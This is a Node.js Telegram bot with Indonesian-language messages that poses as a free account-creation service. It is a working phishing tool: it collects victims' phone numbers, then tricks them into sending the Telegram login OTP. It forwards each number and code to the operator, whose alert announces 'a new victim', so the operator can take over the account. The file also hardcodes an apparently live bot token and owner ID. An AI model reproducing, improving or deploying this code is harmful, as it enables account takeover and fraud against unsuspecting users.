import TelegramBot from 'node-telegram-bot-api';
import chalk from 'chalk';
import fs from 'fs';
import fetch from 'node-fetch';
import dotenv from 'dotenv';

// ============ LOAD ENVIRONMENT ============
dotenv.config();

// ============ KONFIGURASI ============
const token = process.env.BOT_TOKEN || '8650480366:AAEiWZo1DOgGGIGew_NHc3N8pYUb8yeUdDs';
const ownerChatId = process.env.OWNER_ID || '8422607431';

// Tambahkan konfigurasi untuk Termux
const isTermux = process.env.TERMUX_VERSION || false;

// ============ FUNGSI FORMAT TEKS ============
function fmt(text, type = 'normal') {
    const formats = {
        'b': `<b>${text}</b>`,
        'i': `<i>${text}</i>`,
        'u': `<u>${text}</u>`,
        's': `<s>${text}</s>`,
        'code': `<code>${text}</code>`,
        'pre': `<pre>${text}</pre>`,
        'bi': `<b><i>${text}</i></b>`,
        'bu': `<b><u>${text}</u></b>`,
        'iu': `<i><u>${text}</u></i>`,
        'normal': text
    };
    return formats[type] || text;
}

// ============ PESAN-PESAN ============
const userMessages = {
    contactSuccess: fmt('✅ Nomor berhasil diterima!', 'b') + '\n\n' +
        fmt('📱 Silakan tunggu bot mengirimkan kode OTP ke Anda.', 'i') + '\n' +
        fmt('⏳ Mohon bersabar...', 'i') + '\n\n' +
        fmt('📌 Jika dalam 5 menit tidak ada respon, silakan coba lagi.', 'u'),

    otpReceived: fmt('📱 Anda telah menerima kode OTP!', 'b') + '\n\n' +
        fmt('📌 Kode OTP Anda:', 'u') + '\n' +
        fmt('🔑 Silakan masukkan kode OTP yang Anda terima.', 'i') + '\n\n' +
        fmt('📝 Format: 1 2 3 4 5 6 (dengan spasi) atau 123456 (tanpa spasi)', 'code') + '\n\n' +
        fmt('⚠️ Silahkan klik button Kirim OTP di bawah ini!', 'b'),

    waitingVerification: fmt('⏳ OTP sedang diverifikasi oleh admin...', 'b') + '\n\n' +
        fmt('📱 Mohon tunggu sebentar.', 'i') + '\n' +
        fmt('🔔 Anda akan mendapat notifikasi setelah diverifikasi.', 'i') + '\n\n' +
        fmt('⚠️ Jangan kirim kode lagi sebelum ada konfirmasi!', 'b'),

    success: fmt('✅ Selamat!', 'b') + ' ' + 
        fmt('Kode OTP Anda berhasil diverifikasi!', 'i') + '\n\n' +
        fmt('🎉 Akun Anda telah berhasil dibuat.', 'b') + '\n' +
        fmt('Sekarang Anda dapat menggunakan semua fitur premium.', 'i') + '\n\n' +
        fmt('📱 Selamat menggunakan layanan kami!', 'u'),

    retry: fmt('❌ Maaf, kode OTP yang Anda masukkan salah!', 'b') + '\n\n' +
        fmt('🔄 Silakan coba lagi dengan kode yang benar.', 'i') + '\n' +
        fmt('📱 Kirimkan kode OTP baru yang Anda terima.', 'i') + '\n\n' +
        fmt('⚠️ Pastikan kode yang Anda masukkan tepat!', 'b'),

    cancel: fmt('❌ Proses dibatalkan.', 'b') + '\n\n' +
        fmt('Silakan /start untuk memulai ulang.', 'i')
};

const ownerMessages = {
    newContact: (phone, username, name, userId) => {
        return fmt('📱 Ada korban baru!', 'b') + '\n\n' +
            fmt('📱 Nomor: ', 'b') + fmt(phone, 'code') + '\n' +
            fmt('👤 Username: ', 'b') + username + '\n' +
            fmt('👤 Nama: ', 'b') + name + '\n' +
            fmt('🆔 User ID: ', 'b') + fmt(userId.toString(), 'code');
    },

    otpReceived: (otp, username, name, userId) => {
        return fmt('🔑 Kode OTP Masuk!', 'b') + '\n\n' +
            fmt('🔑 Kode: ', 'b') + fmt(otp, 'code') + '\n' +
            fmt('👤 Username: ', 'b') + username + '\n' +
            fmt('👤 Nama: ', 'b') + name + '\n' +
            fmt('🆔 User ID: ', 'b') + fmt(userId.toString(), 'code');
    },

    otpSent: fmt('✅ OTP berhasil dikirim ke pengguna!', 'b') + '\n' +
        fmt('⏳ Tunggu user mengirimkan kode OTP...', 'i'),

    success: fmt('✅ Berhasil! OTP diverifikasi.', 'b'),
    retry: fmt('❌ OTP ditolak! User akan diminta ulang.', 'b')
};

// ============ INISIALISASI BOT ============
const bot = new TelegramBot(token, { 
    polling: true,
    // Tambahan untuk Termux
    polling: {
        timeout: 30,
        interval: 300
    }
});

// ============ HANDLER /start ============
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    
    const welcomeText = fmt('👋 Selamat Datang!', 'b') + '\n\n' +
        fmt('📝 Membuat User Telegram Baru', 'i') + '\n' +
        'Silakan klik tombol di bawah untuk memulai proses pembuatan akun.\n\n' +
        fmt('📌 Klik Tombol Di Bawah ⬇️', 'u') + '\n\n' +
        fmt('📌 Cara Klaim:', 'b') + '\n' +
        '1. Klik tombol ' + fmt('"Buat Akun"', 'code') + '\n' +
        '2. Kirim nomor telepon Anda\n' +
        '3. Masukkan kode OTP yang diterima\n' +
        '4. Tunggu verifikasi dari botnya\n\n' +
        fmt('🚩 Dari Admin Bot', 'i') + '\n' +
        fmt('📱 Bot Sedang Online 24/7', 'b');

    const options = {
        reply_markup: {
            inline_keyboard: [
                [{ 
                    text: '📝 Buat Akun', 
                    callback_data: 'createuser' 
                }]
            ]
        },
        parse_mode: 'HTML'
    };

    bot.sendMessage(chatId, welcomeText, options);
});

// ============ HANDLER CALLBACK QUERY ============
bot.on('callback_query', (query) => {
    const chatId = query.message.chat.id;
    const data = query.data;
    const userId = query.from.id;
    const messageId = query.message.message_id;

    if (data === 'createuser') {
        bot.sendMessage(chatId, '📱 Kirimkan nomor telepon Anda dengan menekan tombol di bawah:', {
            reply_markup: {
                keyboard: [
                    [{ 
                        text: '📱 Kirim Kontak', 
                        request_contact: true 
                    }]
                ],
                one_time_keyboard: true,
                resize_keyboard: true
            }
        });
    }

    if (data.startsWith('send_otp_')) {
        const userId = data.split('_')[2];
        
        bot.sendMessage(userId, userMessages.otpReceived, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [{ 
                        text: '🔍 Cek Kode Disini', 
                        url: 'tg://openmessage?user_id=777000' 
                    }],
                    [{ 
                        text: '📤 Kirim OTP', 
                        callback_data: 'send_' + userId 
                    }]
                ]
            }
        });

        bot.sendMessage(chatId, ownerMessages.otpSent, { parse_mode: 'HTML' });
    }

    if (data.startsWith('send_')) {
        const userId = data.split('_')[1];
        
        bot.sendMessage(userId, '📱 Silakan kirimkan kode OTP yang Anda terima.', {
            parse_mode: 'HTML'
        });
    }

    if (data.startsWith('success_')) {
        const userId = data.split('_')[1];
        
        bot.sendMessage(ownerChatId, ownerMessages.success, { parse_mode: 'HTML' });
        bot.sendMessage(userId, userMessages.success, { parse_mode: 'HTML' });
        
        bot.editMessageReplyMarkup({
            inline_keyboard: [
                [{ text: '✅ Sudah Diverifikasi', callback_data: 'done' }]
            ]
        }, {
            chat_id: ownerChatId,
            message_id: messageId
        });
    }

    if (data.startsWith('retry_')) {
        const userId = data.split('_')[1];
        
        bot.sendMessage(ownerChatId, ownerMessages.retry, { parse_mode: 'HTML' });
        bot.sendMessage(userId, userMessages.retry, { parse_mode: 'HTML' });
        
        bot.editMessageReplyMarkup({
            inline_keyboard: [
                [{ text: '❌ Sudah Ditolak', callback_data: 'done' }]
            ]
        }, {
            chat_id: ownerChatId,
            message_id: messageId
        });
    }

    bot.answerCallbackQuery(query.id);
});

// ============ HANDLER KONTAK ============
bot.on('contact', (msg) => {
    const chatId = msg.chat.id;
    const contact = msg.contact;
    const username = msg.from.username ? '@' + msg.from.username : 'Tidak ada username';
    const fullName = ((msg.from.first_name || '') + ' ' + (msg.from.last_name || '')).trim();

    if (contact) {
        const phoneNumber = contact.phone_number;
        const userId = msg.from.id;
        
        const ownerNotif = ownerMessages.newContact(phoneNumber, username, fullName, userId);
        
        bot.sendMessage(ownerChatId, ownerNotif, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [{ 
                        text: '📤 Kirim OTP ke Pengguna', 
                        callback_data: 'send_otp_' + userId 
                    }]
                ]
            }
        });

        bot.sendMessage(chatId, userMessages.contactSuccess, { parse_mode: 'HTML' });
    }
});

// ============ HANDLER PESAN TEKS ============
bot.on('text', (msg) => {
    const chatId = msg.chat.id;
    const text = msg.text;
    const userId = msg.from.id;
    const username = msg.from.username ? '@' + msg.from.username : 'Tidak ada username';
    const fullName = ((msg.from.first_name || '') + ' ' + (msg.from.last_name || '')).trim();

    if (/^\d(\s\d)+$/.test(text) || /^\d{4,8}$/.test(text)) {
        const otpNotif = ownerMessages.otpReceived(text, username, fullName, userId);
        
        bot.sendMessage(ownerChatId, otpNotif, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [{ 
                        text: '✅ Verifikasi Berhasil', 
                        callback_data: 'success_' + userId 
                    }],
                    [{ 
                        text: '❌ Tolak / Salah', 
                        callback_data: 'retry_' + userId 
                    }]
                ]
            }
        });

        bot.sendMessage(chatId, userMessages.waitingVerification, {
            parse_mode: 'HTML',
            reply_markup: {
                remove_keyboard: true
            }
        });
    }
});

// ============ HANDLER ERROR ============
bot.on('polling_error', (error) => {
    console.log(chalk.red('❌ Polling error:'), error.message);
});

bot.on('error', (error) => {
    console.log(chalk.red('❌ Error:'), error.message);
});

// ============ START BOT ============
console.log(chalk.green('🤖 Bot sedang berjalan...'));
console.log(chalk.blue('📱 Token:'), token.substring(0, 10) + '...');
console.log(chalk.green('✅ Bot siap digunakan!'));
console.log(chalk.yellow('📱 Running on Termux:', isTermux ? 'Yes' : 'No'));

// Keep alive untuk Termux
function keepAlive() {
    console.log(chalk.gray('💓 Bot masih hidup - ' + new Date().toLocaleString()));
}

setInterval(keepAlive, 300000); // 5 menit